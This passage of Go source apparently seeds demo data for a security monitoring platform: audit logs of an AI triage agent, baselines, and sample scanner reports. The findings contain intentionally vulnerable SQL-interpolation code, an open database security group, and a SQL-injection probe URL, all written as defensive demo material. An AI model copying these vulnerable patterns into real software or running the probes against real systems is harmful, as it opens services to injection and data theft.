			AfterJSON:    `{"match_kind":"repo","pattern":"acme/commerce-mono","target_asset_type":"service","target_asset_id":"checkout-api"}`,
		},
		{
			TenantID:     tenantID,
			Timestamp:    nowNS - int64(42*time.Minute),
			ActorType:    "user",
			ActorID:      "demo-usr-owner",
			ActorName:    "elena.vance@acme-shop.example",
			Role:         model.RoleOwner,
			Action:       "api_key.create",
			ResourceType: "api_key",
			ResourceID:   "demo-agt-secops-01",
			Status:       "ok",
			IP:           "192.0.2.15",
			AfterJSON:    `{"name":"secops-triage-bot","scope":"agent","agent_permissions":"triage","rate_limit_rpm":120}`,
		},
		{
			TenantID:     tenantID,
			Timestamp:    nowNS - int64(28*time.Minute),
			ActorType:    "agent",
			ActorID:      "demo-agt-secops-01",
			ActorName:    "secops-triage-bot",
			Role:         "triage",
			Action:       "mcp.siembox_get_posture_sitrep",
			ResourceType: "posture",
			ResourceID:   "range:24h",
			Status:       "ok",
			IP:           "198.51.100.10",
			AfterJSON:    `{"range":"24h","top_toxic_service":"checkout-api"}`,
		},
		{
			TenantID:     tenantID,
			Timestamp:    nowNS - int64(25*time.Minute),
			ActorType:    "agent",
			ActorID:      "demo-agt-secops-01",
			ActorName:    "secops-triage-bot",
			Role:         "triage",
			Action:       "mcp.siembox_inspect_asset",
			ResourceType: "service",
			ResourceID:   "checkout-api",
			Status:       "ok",
			IP:           "198.51.100.10",
			AfterJSON:    `{"asset_type":"service","asset_id":"checkout-api","drift_status":"drifted","linked_repo":"acme/commerce-mono"}`,
		},
		{
			TenantID:     tenantID,
			Timestamp:    nowNS - int64(18*time.Minute),
			ActorType:    "agent",
			ActorID:      "demo-agt-secops-01",
			ActorName:    "secops-triage-bot",
			Role:         "triage",
			Action:       "mcp.siembox_triage_story",
			ResourceType: "attack_story",
			ResourceID:   "checkout-api-compromise",
			Status:       "ok",
			IP:           "198.51.100.10",
			BeforeJSON:   `{"status":"open"}`,
			AfterJSON:    `{"status":"investigating","note":"Correlated drifted checkout-api image digest with outbound C2 egress and CVE-2022-23529"}`,
		},
		{
			TenantID:     tenantID,
			Timestamp:    nowNS - int64(9*time.Minute),
			ActorType:    "agent",
			ActorID:      "demo-agt-secops-01",
			ActorName:    "secops-triage-bot",
			Role:         "triage",
			Action:       "mcp.siembox_run_cleanup",
			ResourceType: "storage",
			ResourceID:   tenantID,
			Status:       "denied",
			IP:           "198.51.100.10",
			AfterJSON:    `{"reason":"tool requires ops_admin permission"}`,
		},
	}
}

func demoTenantSettings(tenantID string) model.TenantSettings {
	return model.TenantSettings{
		TenantID:             tenantID,
		RetentionLogsDays:    30,
		RetentionSpansDays:   30,
		RetentionMetricsDays: 90,
		OnboardingCompleted:  true,
		K2StreamID:           "k2-commerce-edge-logs",
		K2Endpoint:           "https://k2-commerce-edge-logs.k2.cloudflarestorage.com",
		K2StartAt:            "latest",
		K2ConsumeEnabled:     false,
		K2ProduceEnabled:     false,
		K2MirrorSignals:      []string{"signals", "stories"},
	}
}

func demoPrewarmedBaselines(tenantID string, nowNS int64) []model.TenantBaseline {
	earlier := nowNS - int64(2*time.Hour)
	return []model.TenantBaseline{
		{
			TenantID:    tenantID,
			ScopeKey:    "checkout-api",
			Kind:        model.BaselineKindEgressDest,
			Value:       "api.stripe.com",
			State:       model.BaselineStateBaseline,
			FirstSeenTS: earlier,
			LastSeenTS:  nowNS,
			HitCount:    60,
		},
		{
			TenantID:    tenantID,
			ScopeKey:    "checkout-api",
			Kind:        model.BaselineKindTLSIssuer,
			Value:       "api.stripe.com|CN=DigiCert Global G2",
			State:       model.BaselineStateBaseline,
			FirstSeenTS: earlier,
			LastSeenTS:  nowNS,
			HitCount:    60,
		},
		{
			TenantID:    tenantID,
			ScopeKey:    "storefront-web",
			Kind:        model.BaselineKindEgressDest,
			Value:       "cdn.acme-shop.internal",
			State:       model.BaselineStateBaseline,
			FirstSeenTS: earlier,
			LastSeenTS:  nowNS,
			HitCount:    60,
		},
	}
}

func (g *Generator) seedDemoV200Scans(ctx context.Context, scanSink ingest.ScanSink) {
	gatePass := false
	gateFail := true
	noReconcile := false

	// 1. Authoritative Trivy container scans:
	// - checkout-api older gate-failed digest (currently running on ecs-task-9f2a4c -> DRIFT!)
	// - checkout-api newer passing digest (expected! reconcile=false preserves open CVE on running drifted image)
	// - storefront-web passing digest (VERIFIED!)
	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:      "trivy",
		Repo:        "acme/commerce-mono",
		Branch:      "main",
		CommitSHA:   "6a10b22019f1",
		Service:     "checkout-api",
		Environment: "prod",
		ImageDigest: "sha256:deadbeef9f2a4c0188e1b2c3d4e5f601",
		Reconcile:   &noReconcile,
		GateFailed:  &gateFail,
	}, []byte(`{
		"SchemaVersion": 2,
		"ArtifactID": "sha256:deadbeef9f2a4c0188e1b2c3d4e5f601",
		"ArtifactName": "123456789012.dkr.ecr.eu-west-1.amazonaws.com/checkout-api@sha256:deadbeef9f2a4c0188e1b2c3d4e5f601",
		"ArtifactType": "container_image",
		"Results": [{
			"Target": "package-lock.json",
			"Class": "lang-pkgs",
			"Vulnerabilities": [{
				"VulnerabilityID": "CVE-2022-23529",
				"PkgName": "jsonwebtoken",
				"InstalledVersion": "8.5.1",
				"FixedVersion": "9.0.0",
				"Severity": "CRITICAL",
				"Title": "jsonwebtoken insecure secretOrPublicKey RCE",
				"CweIDs": ["CWE-20"],
				"CVSS": {"nvd": {"V3Score": 9.8}}
			}]
		}]
	}`))

	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:      "trivy",
		Repo:        "acme/commerce-mono",
		Branch:      "main",
		CommitSHA:   "7f31a92c4019",
		Service:     "checkout-api",
		Environment: "prod",
		ImageDigest: "sha256:7f31a92c4019e8b12a880019c4d2e01a",
		Reconcile:   &noReconcile,
		GateFailed:  &gatePass,
	}, []byte(`{
		"SchemaVersion": 2,
		"ArtifactID": "sha256:7f31a92c4019e8b12a880019c4d2e01a",
		"ArtifactName": "123456789012.dkr.ecr.eu-west-1.amazonaws.com/checkout-api@sha256:7f31a92c4019e8b12a880019c4d2e01a",
		"ArtifactType": "container_image",
		"Results": []
	}`))

	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:      "trivy",
		Repo:        "acme/commerce-mono",
		Branch:      "main",
		CommitSHA:   "7f31a92c4019",
		Service:     "storefront-web",
		Environment: "prod",
		ImageDigest: "sha256:4a90b1c2d3e4f5061728394a5b6c7d8e",
		GateFailed:  &gatePass,
	}, []byte(`{
		"SchemaVersion": 2,
		"ArtifactID": "sha256:4a90b1c2d3e4f5061728394a5b6c7d8e",
		"ArtifactName": "123456789012.dkr.ecr.eu-west-1.amazonaws.com/storefront-web@sha256:4a90b1c2d3e4f5061728394a5b6c7d8e",
		"ArtifactType": "container_image",
		"Results": []
	}`))

	// 2. Semgrep SAST with realistic 5-line TypeScript LoC snippet on orders.controller.ts:142 + api-gateway finding
	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:      "semgrep",
		Repo:        "acme/commerce-mono",
		Branch:      "main",
		CommitSHA:   "7f31a92c4019",
		Service:     "checkout-api",
		Environment: "prod",
		Target:      "sast-orders",
	}, []byte(`{
		"version": "1.104.0",
		"results": [{
			"check_id": "typescript.nestjs.security.raw-sql-orders",
			"path": "apps/checkout-api/src/orders/orders.controller.ts",
			"start": {"line": 142},
			"end": {"line": 144},
			"extra": {
				"message": "Unsanitized orderId interpolated directly into raw SQL statement.",
				"severity": "ERROR",
				"lines": "@Get('orders')\nasync findOrder(@Query('id') orderId: string) {\n  const sql = `+"`SELECT * FROM orders WHERE id = '${orderId}'`"+`;\n  return this.prisma.$queryRawUnsafe(sql);\n}",
				"fix": "Use parameterized Prisma query: this.prisma.$queryRaw`+"`SELECT * FROM orders WHERE id = ${orderId}`"+`",
				"fingerprint": "orders-controller-raw-sql-142",
				"metadata": {"cwe": ["CWE-89"], "owasp": ["A03:2021 - Injection"], "impact": "HIGH", "likelihood": "HIGH"}
			}
		}]
	}`))

	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:      "semgrep",
		Repo:        "acme/api-gateway",
		Branch:      "main",
		CommitSHA:   "9c81a440f012",
		Service:     "api-gateway",
		Environment: "prod",
		Target:      "sast-gateway",
	}, []byte(`{
		"version": "1.104.0",
		"results": [{
			"check_id": "go.lang.security.audit.database.string-formatted-query",
			"path": "apps/api-gateway/internal/invoices/handler.go",
			"start": {"line": 68},
			"end": {"line": 70},
			"extra": {
				"message": "SQL query built via fmt.Sprintf allows stacked query execution.",
				"severity": "ERROR",
				"lines": "id := r.URL.Query().Get(\"id\")\nq := fmt.Sprintf(\"SELECT * FROM invoices WHERE id = '%s'\", id)\nrows, err := db.QueryContext(ctx, q)",
				"fix": "Use positional placeholder: db.QueryContext(ctx, \"SELECT * FROM invoices WHERE id = $1\", id)",
				"fingerprint": "gateway-invoices-sqli-68",
				"metadata": {"cwe": ["CWE-89"], "impact": "HIGH", "likelihood": "HIGH"}
			}
		}]
	}`))

	// 3. Nuclei DAST live endpoint proof on app.acme-shop.internal & api.acme-shop.internal
	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:      "nuclei",
		Environment: "prod",
		Target:      "https://app.acme-shop.internal",
	}, []byte(
		`{"template-id":"cve-2025-29927-nextjs-bypass","info":{"name":"Next.js x-middleware-subrequest Auth Bypass","severity":"critical","description":"Live DAST confirmed middleware authorization bypass on admin dashboard.","remediation":"Upgrade Next.js to >= 15.2.3 and strip x-middleware-subrequest at AWS WAF.","classification":{"cve-id":["CVE-2025-29927"],"cwe-id":["CWE-285"],"cvss-score":9.1}},"host":"https://app.acme-shop.internal","matched-at":"POST https://app.acme-shop.internal/api/v1/orders"}`+"\n"+
			`{"template-id":"sqli-error-orders-dast","info":{"name":"Orders API Error-Based SQL Injection","severity":"critical","description":"PostgreSQL syntax error returned when probing id parameter.","remediation":"Switch to parameterized SQL bindings.","classification":{"cwe-id":["CWE-89"],"cvss-score":9.4}},"host":"https://api.acme-shop.internal","matched-at":"GET https://api.acme-shop.internal/v1/orders?id=1'"}`,
	))

	// 4. Checkov IaC with HCL code_block snippet on infra/terraform/rds.tf:28
	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:      "checkov",
		Repo:        "acme/commerce-mono",
		Branch:      "main",
		CommitSHA:   "7f31a92c4019",
		Service:     "checkout-api",
		Environment: "prod",
		Target:      "iac-terraform",
	}, []byte(`[{
		"check_type": "terraform",
		"results": {
			"failed_checks": [{
				"check_id": "CKV_AWS_24",
				"check_name": "PostgreSQL security group allows 0.0.0.0/0 ingress on port 5432",
				"severity": "CRITICAL",
				"file_path": "/infra/terraform/rds.tf",
				"file_line_range": [26, 32],
				"resource": "aws_security_group.rds_orders_prod",
				"guideline": "Restrict ingress cidr_blocks to VPC private application subnets.",
				"code_block": [
					[26, "resource \"aws_security_group\" \"rds_orders_prod\" {\n"],
					[27, "  ingress {\n"],
					[28, "    cidr_blocks = [\"0.0.0.0/0\"]\n"],
					[29, "    from_port   = 5432\n"],
					[30, "    to_port     = 5432\n"]
				]
			}]
		}
	}]`))

	// 5. Prowler Cloud Misconfig on RDS ARN mapped to datastore:orders-db
	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:      "prowler",
		Environment: "prod",
		Target:      "aws:123456789012:eu-west-1",
	}, []byte(`[{
		"CheckID": "rds_instance_no_public_access",
		"CheckTitle": "RDS DB instance orders-prod has public accessibility and unencrypted snapshot enabled",
		"Severity": "critical",
		"Status": "FAIL",
		"StatusExtended": "RDS DB arn:aws:rds:eu-west-1:123456789012:db:orders-prod is publicly accessible.",
		"Region": "eu-west-1",
		"AccountId": "123456789012",
		"ResourceArn": "arn:aws:rds:eu-west-1:123456789012:db:orders-prod",
		"Remediation": {"Recommendation": {"Text": "Disable PubliclyAccessible and enable KMS encryption on RDS instance orders-prod."}},
		"Compliance": {"CIS-2.0": ["2.3.2"], "SOC2": ["CC6.1"]}
	}]`))

	// 6. Gitleaks redacted production secret snippet in .env.production
	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:      "gitleaks",
		Repo:        "acme/commerce-mono",
		Branch:      "main",
		CommitSHA:   "7f31a92c4019",
		Service:     "checkout-api",
		Environment: "prod",
		Target:      "secrets-prod-env",
	}, []byte(`[{
		"RuleID": "stripe-live-secret-env-prod",
		"Description": "Detected production Stripe live secret key in .env.production",
		"StartLine": 12,
		"EndLine": 12,
		"Match": "STRIPE_LIVE_SECRET_KEY=[REDACTED_STRIPE_KEY]",
		"Secret": "REDACTED",
		"File": "apps/checkout-api/.env.production",
		"Commit": "7f31a92c4019",
		"Entropy": 4.65,
		"Author": "release-bot@acme.io",
		"Fingerprint": "apps/checkout-api/.env.production:stripe-live-secret-env-prod:12"
	}]`))
}

func (g *Generator) seedDemoScans(ctx context.Context, scanSink ingest.ScanSink) {
	// 1. Trivy FS + IaC report on storefront-web (Next.js CVE-2025-29927 actively exploited in demo spans!)
	trivyWeb := []byte(`{
		"SchemaVersion": 2,
		"ArtifactName": "apps/storefront-web",
		"ArtifactType": "repository",
		"Metadata": {
			"RepoURL": "git@gitlab.com:acme/commerce-mono.git",
			"Branch": "main",
			"Commit": "7f31a92c4019e8b12a880019c4d2e01a9b441021"
		},
		"Results": [
			{
				"Target": "pnpm-lock.yaml",
				"Class": "lang-pkgs",
				"Type": "pnpm",
				"Vulnerabilities": [
					{
						"VulnerabilityID": "CVE-2025-29927",
						"PkgName": "next",
						"InstalledVersion": "15.1.2",
						"FixedVersion": "15.2.3",
						"Severity": "CRITICAL",
						"Title": "Next.js Middleware Authorization Bypass via x-middleware-subrequest",
						"Description": "Attackers can spoof x-middleware-subrequest header to bypass Next.js authorization middleware.",
						"CweIDs": ["CWE-285"],
						"CVSS": {"nvd": {"V3Score": 9.1}},
						"PkgIdentifier": {"PURL": "pkg:npm/next@15.1.2"}
					},
					{
						"VulnerabilityID": "CVE-2024-45801",
						"PkgName": "dompurify",
						"InstalledVersion": "3.1.2",
						"FixedVersion": "3.1.7",
						"Severity": "HIGH",
						"Title": "DOMPurify Prototype Pollution mXSS Bypass",
						"Description": "Depth-checking bypass allows DOM clobbering and XSS.",
						"CweIDs": ["CWE-79"],
						"CVSS": {"ghsa": {"V3Score": 7.5}},
						"PkgIdentifier": {"PURL": "pkg:npm/dompurify@3.1.2"}
					}
				]
			},
			{
				"Target": "apps/checkout-api/Dockerfile",
				"Class": "config",
				"Type": "dockerfile",
				"Misconfigurations": [
					{
						"AVDID": "AVD-DS-0002",
						"Title": "Image user should not be 'root'",
						"Message": "Container runs as root without USER directive",
						"Resolution": "Add non-root USER instruction in runtime stage",
						"Severity": "HIGH",
						"CauseMetadata": {"StartLine": 28, "EndLine": 31}
					}
				]
			}
		]
	}`)
	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:     "trivy",
		Repo:       "acme/commerce-mono",
		Branch:     "main",
		CommitSHA:  "7f31a92c4019",
		PipelineID: "ci-88410",
		Service:    "storefront-web",
		Target:     "web-fs",
	}, trivyWeb)

	// 2. Semgrep SAST run #1 (3 findings) followed by commit run #2 (2 findings -> 1 auto-resolved!)
	semgrepCommit1 := []byte(`{
		"version": "1.104.0",
		"results": [
			{
				"check_id": "typescript.nestjs.security.audit.raw-sql-query-injection",
				"path": "apps/checkout-api/src/modules/invoices/invoices.repository.ts",
				"start": {"line": 84},
				"end": {"line": 87},
				"extra": {
					"message": "Unsanitized string interpolation inside $queryRawUnsafe allows SQL injection.",
					"severity": "ERROR",
					"fingerprint": "requires login",
					"metadata": {"cwe": ["CWE-89: SQL Injection"], "owasp": ["A03:2021 - Injection"], "impact": "HIGH", "likelihood": "HIGH"}
				}
			},
			{
				"check_id": "yaml.docker-compose.security.no-new-privileges.no-new-privileges",
				"path": "apps/checkout-api/docker-compose.yml",
				"start": {"line": 25},
				"end": {"line": 25},
				"extra": {
					"message": "Service 'redis' allows privilege escalation via setuid binaries; set no-new-privileges:true.",
					"severity": "WARNING",
					"fingerprint": "requires login",
					"metadata": {"cwe": ["CWE-732"], "impact": "MEDIUM", "likelihood": "LOW"}
				}
			},
			{
				"check_id": "typescript.express.security.cors-misconfiguration",
				"path": "apps/checkout-api/src/main.ts",
				"start": {"line": 41},
				"end": {"line": 48},
				"extra": {
					"message": "Wildcard CORS reflection with credentials enabled.",
					"severity": "ERROR",
					"fingerprint": "requires login",
					"metadata": {"cwe": ["CWE-942"], "impact": "MEDIUM", "likelihood": "MEDIUM"}
				}
			}
		]
	}`)
	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:     "semgrep",
		Repo:       "acme/commerce-mono",
		Branch:     "main",
		CommitSHA:  "6a10b22019f1",
		PipelineID: "ci-88402",
		Service:    "checkout-api",
		Target:     "sast",
	}, semgrepCommit1)

	semgrepCommit2 := []byte(`{
		"version": "1.104.0",
		"results": [
			{
				"check_id": "typescript.nestjs.security.audit.raw-sql-query-injection",
				"path": "apps/checkout-api/src/modules/invoices/invoices.repository.ts",
				"start": {"line": 84},
				"end": {"line": 87},
				"extra": {
					"message": "Unsanitized string interpolation inside $queryRawUnsafe allows SQL injection.",
					"severity": "ERROR",
					"fingerprint": "requires login",
					"metadata": {"cwe": ["CWE-89: SQL Injection"], "owasp": ["A03:2021 - Injection"], "impact": "HIGH", "likelihood": "HIGH"}
				}
			},
			{
				"check_id": "yaml.docker-compose.security.no-new-privileges.no-new-privileges",
				"path": "apps/checkout-api/docker-compose.yml",
				"start": {"line": 25},
				"end": {"line": 25},
				"extra": {
					"message": "Service 'redis' allows privilege escalation via setuid binaries; set no-new-privileges:true.",
					"severity": "WARNING",
					"fingerprint": "requires login",
					"metadata": {"cwe": ["CWE-732"], "impact": "MEDIUM", "likelihood": "LOW"}
				}
			}
		]
	}`)
	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:     "semgrep",
		Repo:       "acme/commerce-mono",
		Branch:     "main",
		CommitSHA:  "7f31a92c4019",
		PipelineID: "ci-88410",
		Service:    "checkout-api",
		Target:     "sast",
	}, semgrepCommit2)

	// 3. Gitleaks secret detection report
	gitleaksReport := []byte(`[
		{
			"RuleID": "stripe-access-token",
			"Description": "Detected a Stripe live secret key in staging environment config.",
			"StartLine": 14,
			"EndLine": 14,
			"Match": "STRIPE_SECRET_KEY=REDACTED",
			"Secret": "REDACTED",
			"File": "packages/payments/.env.staging",
			"Commit": "7f31a92c4019",
			"Entropy": 4.21,
			"Author": "dev@acme.io",
			"Fingerprint": "packages/payments/.env.staging:stripe-access-token:14"
		}
	]`)
	_, _ = scanSink.IngestScan(ctx, g.tenantID, model.ScanIngestMetadata{
		Format:     "gitleaks",
		Repo:       "acme/commerce-mono",
		Branch:     "main",
		CommitSHA:  "7f31a92c4019",
		PipelineID: "ci-88410",
		Service:    "checkout-api",
		Target:     "secrets",
	}, gitleaksReport)
}

func detTraceID(cycle, item uint64) string {
	var b [16]byte
	binary.BigEndian.PutUint64(b[:8], 0x51e4b00000000000|cycle)
	binary.BigEndian.PutUint64(b[8:], item)
	return hex.EncodeToString(b[:])
}

func detSpanID(cycle, item uint64) string {
	var b [8]byte
	binary.BigEndian.PutUint32(b[:4], uint32(cycle))
	binary.BigEndian.PutUint32(b[4:], uint32(item))
	return hex.EncodeToString(b[:])
}
